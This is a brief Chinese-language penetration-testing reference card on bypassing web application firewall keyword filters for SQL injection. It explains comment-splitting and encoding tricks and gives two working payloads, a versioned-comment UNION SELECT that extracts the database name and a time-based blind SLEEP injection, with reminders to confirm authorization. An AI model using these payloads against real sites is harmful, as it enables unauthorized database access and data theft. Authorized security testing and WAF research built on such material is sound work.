# SQL 注入绕过 WAF（关键词过滤）

## 基本信息
- 分类：Web 攻击
- 风险等级：高
- 适用场景：存在 WAF 的 SQLi 测试

## 技术原理
WAF 通常拦截 `union select`、`sleep()` 等关键字，可通过编码、注释拆分绕过。

## Payload 示例
```sql
?id=1 /*!50000union*/ /*!50000select*/ 1,2,database()
```

```sql
?id=1 AND (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END)
```

## 注意事项
- 避免对生产环境造成性能影响
- 测试前确认授权范围